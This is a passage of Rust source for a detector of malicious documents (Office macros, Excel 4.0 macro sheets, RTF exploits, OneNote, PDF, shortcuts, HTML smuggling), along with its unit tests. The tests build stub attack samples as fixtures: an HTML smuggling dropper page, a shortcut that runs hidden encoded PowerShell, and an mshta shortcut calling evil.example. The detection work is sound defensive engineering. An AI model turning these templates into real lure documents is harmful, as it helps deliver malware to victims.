        let (mut v, mut s, mut n) = (vec![], start, 0);
        while s < END && v.len() < cap && n <= fat.len() {
            let Some(b) = sector(s) else { break };
            v.extend_from_slice(b);
            s = fat.get(s as usize).copied().unwrap_or(u32::MAX);
            n += 1;
        }
        v.truncate(cap);
        v
    };
    let dir = chain(u32at(data, 0x30), 2001 * 128);
    let Some(root) = dir.get(..128) else { return out };
    let size_of = |e: &[u8]| if shift == 9 { u32at(e, 120) as usize } else { e.get(120..128).map_or(0, |b| u64::from_le_bytes(b.try_into().unwrap()) as usize) };
    let cutoff = u32at(data, 0x38) as usize;
    let mini = chain(u32at(root, 116), size_of(root).min(PDF_BUDGET));
    let minifat: Vec<u32> = chain(u32at(data, 0x3c), (u32at(data, 0x40) as usize).saturating_mul(ss).min(64 << 20))
        .chunks_exact(4).map(|c| u32::from_le_bytes(c.try_into().unwrap())).collect();
    let mss = 1usize << u16at(0x20).min(12);
    let mut left = PDF_BUDGET;
    for e in dir.chunks_exact(128).skip(1) {
        if e[66] != 2 {
            continue; // storages and empty slots
        }
        let size = size_of(e).min(left);
        let start = u32at(e, 116);
        let body = if size_of(e) < cutoff {
            let (mut v, mut s, mut n) = (vec![], start, 0);
            while s < END && v.len() < size && n <= minifat.len() {
                let Some(b) = mini.get(s as usize * mss..s as usize * mss + mss) else { break };
                v.extend_from_slice(b);
                s = minifat.get(s as usize).copied().unwrap_or(u32::MAX);
                n += 1;
            }
            v.truncate(size);
            v
        } else {
            chain(start, size)
        };
        // name length in bytes, with the terminating NUL
        let units: Vec<u16> = e[..(u16::from_le_bytes([e[64], e[65]]) as usize).min(64).saturating_sub(2)]
            .chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
        left -= body.len();
        out.push((ole_name(&units), body));
        if left == 0 || out.len() >= 2000 {
            break;
        }
    }
    out
}

pub const XLM_EXEC: &str = "Document: Excel 4.0 macro runs commands";

/// Excel 4.0 macros in a BIFF8 Workbook stream: a BOUNDSHEET of type macro sheet, and FORMULA records calling
/// EXEC/CALL/REGISTER (ptgFuncVar 0x22/0x42/0x62 + argc + function 110/150/149) or naming URLDownloadToFile.
fn xls_xlm(wb: &[u8]) -> Vec<String> {
    let (mut p, mut sheet, mut hidden, mut calls) = (0, false, false, false);
    while p + 4 <= wb.len() {
        let (t, n) = (u16::from_le_bytes([wb[p], wb[p + 1]]), u16::from_le_bytes([wb[p + 2], wb[p + 3]]) as usize);
        let body = &wb[p + 4..(p + 4 + n).min(wb.len())];
        match t {
            0x85 if body.len() >= 6 && body[5] == 1 => { sheet = true; hidden |= body[4] & 3 == 2 }
            0x06 if body.len() > 22 => calls |= xlm_calls(&body[22..]),
            _ => {}
        }
        p += 4 + n;
    }
    let text = String::from_utf8_lossy(wb).to_lowercase();
    if !sheet {
        vec![]
    } else if calls || text.contains("urldownloadtofile") {
        vec![XLM_EXEC.into()]
    } else if hidden || text.contains("auto_open") {
        vec!["Suspicious document: hidden or auto-run Excel 4.0 macro sheet".into()]
    } else {
        vec![MACROS.into()]
    }
}

fn has_vba(data: &[u8]) -> bool {
    find(data, &utf16("_VBA_PROJECT")).is_some() || has(data, "_VBA_PROJECT") || find(data, b"\x00Attribut").is_some()
}

/// An OLE2 file (legacy .doc/.xls/.ppt or an OOXML vbaProject.bin) with an auto-run macro that runs commands
/// or downloads. Module source is compressed; each container starts `01 hh hh 00 "Attribut"`.
pub fn vba_autorun(data: &[u8]) -> bool {
    let mut text: Vec<u8> = data.iter().filter(|&&b| b != 0).copied().collect();
    let mut from = 0;
    while let Some(i) = data[from..].windows(9).position(|w| w == b"\x00Attribut") {
        let at = from + i;
        if at >= 3 && data[at - 3] == 1 {
            text.extend(ovba(&data[at - 3..]));
        }
        from = at + 1;
    }
    AUTORUN.iter().any(|a| has(&text, a)) && DANGER.iter().any(|d| has(&text, d))
}

// --- entry ----------------------------------------------------------------------------

/// Findings for a document's bytes; picks the format by its magic, so a renamed file is still checked.
pub fn check(data: &[u8]) -> Vec<String> {
    if is_pdf(data) {
        check_pdf(data, &pdf_parts(data))
    } else if data.starts_with(LNK) {
        lnk(data)
    } else if data.starts_with(OLE) {
        let xlm: Vec<String> = ole_streams(data).iter().filter(|s| s.0 == "Workbook" || s.0 == "Book").flat_map(|s| xls_xlm(&s.1)).collect();
        if !xlm.is_empty() {
            xlm
        } else if !has_vba(data) {
            vec![]
        } else if vba_autorun(data) {
            vec![AUTORUN_MACRO.into()]
        } else {
            vec![MACROS.into()]
        }
    } else if data.starts_with(b"{\\rt") {
        // Word accepts any "{\rt..." header, so exploits often drop the "f"
        rtf(data)
    } else if data.starts_with(ONENOTE) {
        let mut mz = false;
        let mut from = 0;
        while let Some(i) = data[from..].windows(16).position(|w| w == ONE_FILE) {
            from += i + 16;
            mz |= data.get(from + 20..).is_some_and(|d| d.starts_with(b"MZ"));
        }
        if from > 0 && (mz || names_program(data, true)) {
            vec!["Document: OneNote with embedded program".into()]
        } else {
            vec![]
        }
    } else if is_html(data) {
        smuggling(data)
    } else {
        vec![]
    }
}

#[cfg(test)]
pub mod tests {
    use super::*;

    /// MS-OVBA container holding `text` as literals only (enough for tests; real files use copy tokens too).
    fn ovba_literal(text: &[u8]) -> Vec<u8> {
        let mut body = vec![];
        for c in text.chunks(8) {
            body.push(0);
            body.extend_from_slice(c);
        }
        let h = (body.len() + 2 - 3) as u16 | 0b011 << 12 | 0x8000;
        let mut out = vec![1];
        out.extend(h.to_le_bytes());
        out.extend(body);
        out
    }

    fn ole(body: &[u8]) -> Vec<u8> {
        let mut v = OLE.to_vec();
        v.extend(vec![0; 500]);
        v.extend(utf16("_VBA_PROJECT"));
        v.extend(body);
        v
    }

    #[test]
    fn pdf_rules() {
        assert_eq!(check(b"%PDF-1.7\n1 0 obj<</OpenAction 2 0 R>>\n2 0 obj<</S/JavaScript/JS(app.alert(1))>>"),
                   ["Document: PDF runs JavaScript on open"]);
        // hex-escaped names
        assert_eq!(check(b"%PDF-1.4\n<</AA<</O<</S/J#61vaScript/J#53 (x)>>>>>>"), ["Document: PDF runs JavaScript on open"]);
        assert_eq!(check(b"%PDF-1.4\n<</OpenAction<</S/Launch/F(cmd.exe)>>>>"), ["Document: PDF launches a program"]);
        assert_eq!(check(b"%PDF-1.4\n<</Type/EmbeddedFile/Length 4>>stream\nMZ\x90\0endstream"),
                   ["Suspicious document: PDF carries a program"]);
        assert_eq!(check(b"%PDF-1.4\n<</Type/Filespec/F(invoice.js)/EF<</F 3 0 R>>>>3 0 obj<</Type/EmbeddedFile>>"),
                   ["Suspicious document: PDF carries a program"]);
        // a normal PDF: OpenAction for the first view, JavaScript-looking bytes only inside a stream, a .json attachment
        assert!(check(b"%PDF-1.4\n<</OpenAction[3 0 R/Fit]>>stream\n/JS /JavaScript endstream<</Type/EmbeddedFile/F(data.json)>>").is_empty());
    }

    #[test]
    fn ovba_copy_tokens() {
        // literals "abc", then a copy token: offset 3, length 6
        assert_eq!(ovba(&[1, 0x05, 0xb0, 0x08, b'a', b'b', b'c', 0x03, 0x20]), b"abcabcabc");
        assert_eq!(ovba(&ovba_literal(b"Attribute VB_Name")), b"Attribute VB_Name");
    }

    #[test]
    fn office_macros() {
        assert!(check(&OLE.repeat(10)).is_empty());
        assert_eq!(check(&ole(&ovba_literal(b"Attribute VB_Name = \"M\"\r\nSub Hello()\r\nEnd Sub"))), [MACROS]);
        let src = b"Attribute VB_Name = \"ThisDocument\"\r\nSub AutoOpen()\r\nShell \"calc\"\r\nEnd Sub";
        assert_eq!(check(&ole(&ovba_literal(src))), [AUTORUN_MACRO]);
        // auto-run without a dangerous call stays "macros"
        assert_eq!(check(&ole(&ovba_literal(b"Attribute VB_Name = \"A\"\r\nSub Document_Open()\r\nMsgBox 1\r\nEnd Sub"))), [MACROS]);
    }

    #[test]
    fn rtf_rules() {
        assert_eq!(check(b"{\\rtf1{\\object\\objemb{\\*\\objclass Equation.3}{\\*\\objdata 0105}}}"),
                   ["Document: RTF Equation Editor exploit (CVE-2017-11882 / CVE-2018-0802)"]);
        assert_eq!(check(b"{\\rtx{\\object\\objemb{\\*\\objdata 01050000020000000b0000004571756174696f6e2e3300}}}"),
                   ["Document: RTF Equation Editor exploit (CVE-2017-11882 / CVE-2018-0802)"]);
        assert_eq!(check(b"{\\rtf1{\\object\\objautlink\\objupdate{\\*\\objdata 0105}}}"),
                   ["Suspicious document: RTF object updates itself on open"]);
        assert!(check(b"{\\rtf1\\ansi Hello {\\b world}}").is_empty());
    }

    #[test]
    fn onenote_rules() {
        let one = |payload: &[u8], name: &str| {
            let mut v = ONENOTE.to_vec();
            v.extend(vec![0; 100]);
            v.extend(utf16(name));
            v.extend(ONE_FILE);
            v.extend(vec![0; 20]);
            v.extend(payload);
            v
        };
        assert_eq!(check(&one(b"MZ\x90\0", "photo.png")), ["Document: OneNote with embedded program"]);
        assert_eq!(check(&one(b"<html>", "Open.hta")), ["Document: OneNote with embedded program"]);
        assert!(check(&one(b"\x89PNG", "photo.png")).is_empty());
        assert!(check(&one(b"{}", "data.json")).is_empty());
    }

    /// A minimal OLE2 file (512-byte sectors): streams under 4096 bytes go to the mini stream, like real files.
    /// Up to 3 streams (one directory sector).
    pub fn cfb(streams: &[(&str, &[u8])]) -> Vec<u8> {
        const EOC: u32 = 0xffff_fffe;
        fn put(data: &[u8], fat: &mut Vec<u32>, secs: &mut Vec<u8>) -> u32 {
            let start = fat.len() as u32;
            let n = data.len().div_ceil(512).max(1);
            for k in 0..n {
                fat.push(if k + 1 < n { start + k as u32 + 1 } else { EOC });
            }
            let base = secs.len();
            secs.extend(data);
            secs.resize(base + n * 512, 0);
            start
        }
        let entry = |name: &str, kind: u8, start: u32, size: usize| {
            let mut e = vec![0u8; 128];
            let w: Vec<u8> = name.encode_utf16().chain([0]).flat_map(|c| c.to_le_bytes()).collect();
            e[..w.len()].copy_from_slice(&w);
            e[64..66].copy_from_slice(&(w.len() as u16).to_le_bytes());
            e[66] = kind;
            e[68..80].copy_from_slice(&[0xff; 12]); // no siblings or child
            e[116..120].copy_from_slice(&start.to_le_bytes());
            e[120..128].copy_from_slice(&(size as u64).to_le_bytes());
            e
        };
        // sectors: 0 FAT, 1 directory, 2 mini FAT, then the mini stream and the big streams
        let (mut fat, mut secs) = (vec![0xffff_fffd, EOC, EOC], vec![]);
        let (mut mini, mut minifat, mut dir) = (vec![], vec![], vec![]);
        for (name, body) in streams {
            let start = if body.len() < 4096 {
                let s = minifat.len() as u32;
                let n = body.len().div_ceil(64).max(1);
                minifat.extend((0..n).map(|k| if k + 1 < n { s + k as u32 + 1 } else { EOC }));
                mini.extend_from_slice(body);
                mini.resize(minifat.len() * 64, 0);
                s
            } else {
                u32::MAX // set below
            };
            dir.push((name.to_string(), start, body.to_vec()));
        }
        let mini_start = put(&mini, &mut fat, &mut secs);
        let mut dir_sec = entry("Root Entry", 5, mini_start, mini.len());
        for (name, start, body) in &dir {
            let start = if *start == u32::MAX { put(body, &mut fat, &mut secs) } else { *start };
            dir_sec.extend(entry(name, 2, start, body.len()));
        }
        dir_sec.resize(512, 0);
        let words = |v: &[u32]| { let mut s: Vec<u8> = v.iter().flat_map(|x| x.to_le_bytes()).collect(); s.resize(512, 0xff); s };
        let mut h = OLE.to_vec();
        h.resize(512, 0);
        for (at, v) in [(0x2c, 1u32), (0x30, 1), (0x38, 4096), (0x3c, 2), (0x40, 1), (0x44, EOC), (0x4c, 0)] {
            h[at..at + 4].copy_from_slice(&v.to_le_bytes());
        }
        h[0x1e..0x22].copy_from_slice(&[9, 0, 6, 0]);
        h[0x50..].fill(0xff);
        [h, words(&fat), dir_sec, words(&minifat), secs].concat()
    }

    #[test]
    fn ole_streams_are_read() {
        let big: Vec<u8> = (0..5000u32).map(|i| i as u8).collect();
        let f = cfb(&[("\u{5}SummaryInformation", b"summary"), ("Data", &big), ("WordDocument", &[7; 100])]);
        assert_eq!(ole_streams(&f), [("SummaryInformation".to_string(), b"summary".to_vec()), ("Data".into(), big), ("WordDocument".into(), vec![7; 100])]);
        assert_eq!(ole_name(&[0x4840, 0x3800 + 10 + (11 << 6), 0x4800 + 12]), "!ABC"); // MSI table names
        assert!(ole_streams(&f[..600]).len() < 3); // cut short: no panic
    }

    /// An RTF holding one embedded OLE1 object of `class`, its hex split by `sep` every 16 bytes.
    pub fn rtf_object(class: &str, native: &[u8], sep: &str) -> Vec<u8> {
        let c = format!("{class}\0");
        let obj = [&0x0501u32.to_le_bytes()[..], &2u32.to_le_bytes(), &(c.len() as u32).to_le_bytes(), c.as_bytes(),
                   &0u32.to_le_bytes(), &0u32.to_le_bytes(), &(native.len() as u32).to_le_bytes(), native].concat();
        let hex: Vec<String> = obj.chunks(16).map(hex::encode).collect();
        format!("{{\\rtf1{{\\object\\objemb{{\\*\\objclass {class}}}{{\\*\\objdata {}}}}}}}", hex.join(sep)).into_bytes()
    }

    pub fn package(name: &str, data: &[u8]) -> Vec<u8> {
        let tmp = format!("C:\\Temp\\{name}\0");
        [&2u16.to_le_bytes()[..], name.as_bytes(), b"\0", format!("C:\\{name}\0").as_bytes(), &0x0003_0000u32.to_le_bytes(),
         &(tmp.len() as u32).to_le_bytes(), tmp.as_bytes(), &(data.len() as u32).to_le_bytes(), data].concat()
    }

    #[test]
    fn rtf_objects_are_decoded() {
        let pkg = package("invoice.exe", b"MZ\x90\0payload");
        // hex padded with a control word and an ignorable group, as exploit kits do
        let rtf = rtf_object("Package", &pkg, "\\par{\\*\\junk 00}\r\n");
        assert_eq!(embedded(&rtf), (".rtf", vec![("invoice.exe".to_string(), b"MZ\x90\0payload".to_vec())]));
        assert_eq!(check(&rtf), ["Suspicious document: RTF carries a program (OLE package)", "Suspicious document: RTF object data is obfuscated"]);
        // the Equation Editor object, found by its decoded class even though the hex hides the name
        let eq = rtf_object("Equation.3", &cfb(&[("Equation Native", &[0x1c, 0, 0, 0, 2, 0])]), "\n");
        assert_eq!(check(&eq), ["Document: RTF Equation Editor exploit (CVE-2017-11882 / CVE-2018-0802)"]);
    }

    #[test]
    fn clean_rtf_object_stays_clean() {
        // Word's usual layout: a Paint picture, plain hex in lines
        let rtf = rtf_object("PBrush", b"BM\x36\0\0\0\0\0\0\0\x36\0\0\0", "\r\n");
        assert!(check(&rtf).is_empty());
        assert_eq!(embedded(&rtf).1.len(), 1);
    }

    fn b64(data: &[u8]) -> String {
        const T: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        data.chunks(3).flat_map(|c| {
            let n = (c[0] as u32) << 16 | (*c.get(1).unwrap_or(&0) as u32) << 8 | *c.get(2).unwrap_or(&0) as u32;
            (0..4).map(move |i| if i <= c.len() { T[(n >> (18 - 6 * i) & 63) as usize] as char } else { '=' })
        }).collect()
    }

    pub fn smuggling_page(payload: &[u8]) -> Vec<u8> {
        let s = b64(payload);
        let (a, b) = s.split_at(s.len() / 2);
        format!("<!DOCTYPE html><html><body><script>\nvar d = \"{a}\" +\n  \"{b}\";\nvar bin = atob(d), u = new Uint8Array(bin.length);\n\
                 var blob = new Blob([u], {{type: 'application/octet-stream'}});\nvar a = document.createElement('a');\n\
                 a.href = URL.createObjectURL(blob); a.download = 'invoice.iso'; a.click();\n</script></body></html>").into_bytes()
    }

    #[test]
    fn html_smuggling() {
        let mut exe = b"MZ\x90\0".to_vec();
        exe.extend((0..2000u32).map(|i| (i * 7) as u8));
        let page = smuggling_page(&exe);
        assert_eq!(check(&page), ["Document: HTML smuggling drops a file (exe)"]);
        assert_eq!(embedded(&page), (".html", vec![("smuggled1.exe".to_string(), exe.clone())]));
        // the same as a byte array
        let list: Vec<String> = exe.iter().map(|b| b.to_string()).collect();
        let arr = format!("<html><script>var u = new Uint8Array([{}]); var b = new Blob([u]); var a = document.createElement('a'); \
                           a.href = URL.createObjectURL(b); a.download = 'x.exe'; a.click();</script></html>", list.join(","));
        assert_eq!(embedded(arr.as_bytes()).1, [("smuggled1.exe".to_string(), exe)]);
    }

    #[test]
    fn clean_html_download_stays_clean() {
        // an "export" button over a big inline image: a download, but nothing smuggled
        let mut png = b"\x89PNG\r\n\x1a\n".to_vec();
        png.extend(vec![0x55; 3000]);
        let page = String::from_utf8(smuggling_page(&png)).unwrap().replace("<body>", "<body><img src=\"data:image/png;base64,iVBORw0KGgo\">");
        assert!(check(page.as_bytes()).is_empty() && embedded(page.as_bytes()).1.is_empty());
        assert!(check(b"<html><body><a href=\"setup.exe\" download>Download</a></body></html>").is_empty());
    }

    /// A UDF-only image (ECMA-167, 2048-byte blocks): files in the root and in one folder, each in one block.
    pub fn udf(root: &[(&str, &[u8])], folder: &[(&str, &[u8])]) -> Vec<u8> {
        const S: usize = 2048;
        const PART: usize = 270;
        let mut img = vec![0u8; 400 * S];
        fn w(img: &mut [u8], at: usize, v: &[u8]) { img[at..at + v.len()].copy_from_slice(v) }
        for (s, id) in [(16, b"BEA01"), (17, b"NSR02"), (18, b"TEA01")] { w(&mut img, s * S + 1, id) }
        w(&mut img, 256 * S, &2u16.to_le_bytes());
        w(&mut img, 256 * S + 16, &(3 * S as u32).to_le_bytes());
        w(&mut img, 256 * S + 20, &257u32.to_le_bytes());
        w(&mut img, 257 * S, &5u16.to_le_bytes());
        w(&mut img, 257 * S + 188, &(PART as u32).to_le_bytes());
        w(&mut img, 258 * S, &6u16.to_le_bytes()); // file set descriptor at block 0
        w(&mut img, 259 * S, &8u16.to_le_bytes());
        w(&mut img, PART * S, &256u16.to_le_bytes());
        w(&mut img, PART * S + 404, &1u32.to_le_bytes()); // root File Entry at block 1
        // File Entry at `lbn`: a folder holds its identifiers inline, a file points at one data block
        let fe = |img: &mut Vec<u8>, lbn: usize, dir: bool, body: &[u8], data_lbn: usize| {
            let at = (PART + lbn) * S;
            w(img, at, &261u16.to_le_bytes());
            img[at + 27] = if dir { 4 } else { 5 };
            w(img, at + 34, &(if dir { 3u16 } else { 0 }).to_le_bytes());
            w(img, at + 56, &(body.len() as u32).to_le_bytes());
            if dir {
                w(img, at + 172, &(body.len() as u32).to_le_bytes());
                w(img, at + 176, body);
            } else {
                w(img, at + 172, &8u32.to_le_bytes());
                w(img, at + 176, &(body.len() as u32).to_le_bytes());
                w(img, at + 180, &(data_lbn as u32).to_le_bytes());
                w(img, (PART + data_lbn) * S, body);
            }
        };
        let fid = |name: &str, lbn: usize, dir: bool| {
            let mut f = vec![0u8; 38];
            f[..2].copy_from_slice(&257u16.to_le_bytes());
            f[18] = if dir { 2 } else { 0 };
            f[19] = name.len() as u8 + 1;
            f[24..28].copy_from_slice(&(lbn as u32).to_le_bytes());
            f.push(8);
            f.extend(name.as_bytes());
            f.resize(f.len().div_ceil(4) * 4, 0);
            f
        };
        let (mut next, mut data) = (2, 100);
        let mut files = |img: &mut Vec<u8>, list: &[(&str, &[u8])], next: &mut usize| -> Vec<u8> {
            let mut ids = fid("", 1, true); // the parent link
            ids[18] = 0x0a;
            for (name, body) in list {
                fe(img, *next, false, body, data);
                ids.extend(fid(name, *next, false));
                *next += 1;
                data += 1;
            }
            ids
        };
        let mut root_ids = files(&mut img, root, &mut next);
        if !folder.is_empty() {
            let dir_lbn = next;
            next += 1;
            let sub = files(&mut img, folder, &mut next);
            fe(&mut img, dir_lbn, true, &sub, 0);
            root_ids.extend(fid("docs", dir_lbn, true));
        }
        fe(&mut img, 1, true, &root_ids, 0);
        img
    }

    #[test]
    fn udf_images_are_listed() {
        let img = udf(&[("invoice.lnk", b"L\0\0\0shortcut")], &[("readme.txt", b"hello")]);
        assert!(is_udf(&img));
        assert_eq!(embedded(&img), (".udf", vec![("invoice.lnk".to_string(), b"L\0\0\0shortcut".to_vec()), ("docs/readme.txt".into(), b"hello".to_vec())]));
        assert!(udf_files(&img[..300 * 2048]).len() <= 2); // cut short: no panic
    }

    #[test]
    fn excel4_macro_sheets() {
        let rec = |t: u16, body: &[u8]| [&t.to_le_bytes()[..], &(body.len() as u16).to_le_bytes(), body].concat();
        // BOUNDSHEET: position, very hidden (2), macro sheet (1), name
        let sheet = |dt: u8| rec(0x85, &[0, 0, 0, 0, 2, dt, 2, 0, b'M', b'1']);
        let mut exec = vec![0u8; 22]; // FORMULA header, then rgce: ptgStr "calc", ptgFuncVar EXEC
        exec.extend([0x17, 4, 0, b'c', b'a', b'l', b'c', 0x42, 1, 110, 0]);
        let xls = |recs: Vec<Vec<u8>>| cfb(&[("Workbook", &recs.concat())]);
        assert_eq!(check(&xls(vec![sheet(1), rec(0x06, &exec)])), [XLM_EXEC]);
        assert_eq!(check(&xls(vec![sheet(1)])), ["Suspicious document: hidden or auto-run Excel 4.0 macro sheet"]);
        // a plain worksheet with the same formula bytes stays clean
        assert!(check(&xls(vec![sheet(0), rec(0x06, &exec)])).is_empty());
    }

    pub fn zlib(data: &[u8]) -> Vec<u8> {
        use std::io::Write;
        let mut e = flate2::write::ZlibEncoder::new(vec![], flate2::Compression::default());
        e.write_all(data).unwrap();
        e.finish().unwrap()
    }

    pub fn flate_obj(n: u32, dict: &str, body: &[u8]) -> Vec<u8> {
        let z = zlib(body);
        let mut v = format!("{n} 0 obj\n<</Filter/FlateDecode{dict}/Length {}>>stream\r\n", z.len()).into_bytes();
        v.extend(z);
        v.extend(b"\r\nendstream\nendobj\n");
        v
    }

    #[test]
    fn pdf_names_inside_object_streams() {
        let mut pdf = b"%PDF-1.7\n".to_vec();
        pdf.extend(flate_obj(4, "/Type/ObjStm/N 2/First 8", b"1 0 2 20 <</OpenAction 2 0 R>> <</S/JavaScript/JS(app.alert(1))>>"));
        assert_eq!(check(&pdf), ["Document: PDF runs JavaScript on open"]);
    }

    #[test]
    fn pdf_embedded_files_are_extracted() {
        let mut pdf = b"%PDF-1.7\n3 0 obj\n<</Type/Filespec/F(invoice.pdf.exe)/UF(invoice.pdf.exe)/EF<</F 5 0 R>>>>\nendobj\n".to_vec();
        pdf.extend(flate_obj(5, "/Type/EmbeddedFile", b"MZ\x90\0payload"));
        assert_eq!(embedded(&pdf).1, [("invoice.pdf.exe".to_string(), b"MZ\x90\0payload".to_vec())]);
        assert_eq!(check(&pdf), ["Suspicious document: PDF carries a program"]);
    }

    #[test]
    fn clean_pdf_stays_clean() {
        // the usual shape: OpenAction to fit the first page, compressed page content and fonts
        let mut pdf = b"%PDF-1.7\n1 0 obj\n<</Type/Catalog/Pages 2 0 R/OpenAction[3 0 R/Fit]>>\nendobj\n".to_vec();
        pdf.extend(flate_obj(4, "", b"BT /F1 12 Tf 72 712 Td (Hello, world) Tj ET"));
        pdf.extend(flate_obj(6, "/Type/ObjStm/N 1/First 4", b"7 0 <</Type/Font/Subtype/Type1/BaseFont/Helvetica>>"));
        assert!(check(&pdf).is_empty());
        assert!(embedded(&pdf).1.is_empty());
        assert!(pdf_parts(&pdf).inflated.windows(5).any(|w| w == b"Hello"));
    }

    /// A shortcut with a relative path and arguments (MS-SHLLINK, Unicode strings).
    pub fn lnk_file(target: &str, args: &str) -> Vec<u8> {
        let mut v = LNK.to_vec();
        v.extend(0x8u32.wrapping_add(0x20).wrapping_add(0x80).to_le_bytes()); // HasRelativePath | HasArguments | IsUnicode
        v.resize(0x4c, 0);
        for s in [target, args] {
            let w: Vec<u16> = s.encode_utf16().collect();
            v.extend((w.len() as u16).to_le_bytes());
            v.extend(w.iter().flat_map(|c| c.to_le_bytes()));
        }
        v
    }

    #[test]
    fn shortcut_running_encoded_powershell() {
        let ps = "..\\..\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe";
        let lnk = lnk_file(ps, "-w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA");
        assert_eq!(lnk_command(&lnk).unwrap().1, "-w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA");
        assert!(check(&lnk).contains(&"Shortcut: runs powershell with encoded arguments".to_string()));
        let dl = lnk_file("C:\\Windows\\System32\\mshta.exe", "https://evil.example/a.hta");
        assert!(check(&dl).contains(&"Shortcut: runs mshta with download arguments".to_string()));
    }

    #[test]
    fn clean_shortcut_stays_clean() {
        assert!(check(&lnk_file("..\\Program Files\\Mozilla Firefox\\firefox.exe", "-P default")).is_empty());
        // admin shortcuts run cmd and PowerShell with plain arguments all the time
        assert!(check(&lnk_file("C:\\Windows\\System32\\cmd.exe", "/k cd /d C:\\Tools")).is_empty());
    }

    #[test]
    fn onenote_files_are_extracted() {
        let mut one = ONENOTE.to_vec();
        one.extend(vec![0; 100]);
        let hta = b"<html><hta:application/><script>new ActiveXObject('WScript.Shell')</script>";
        one.extend(ONE_FILE);
        one.extend((hta.len() as u64).to_le_bytes());
        one.extend([0; 12]);
        one.extend(hta);
        one.extend(vec![0; 50]);
        assert_eq!(embedded(&one).1, [("embedded1.hta".to_string(), hta.to_vec())]);
    }
}
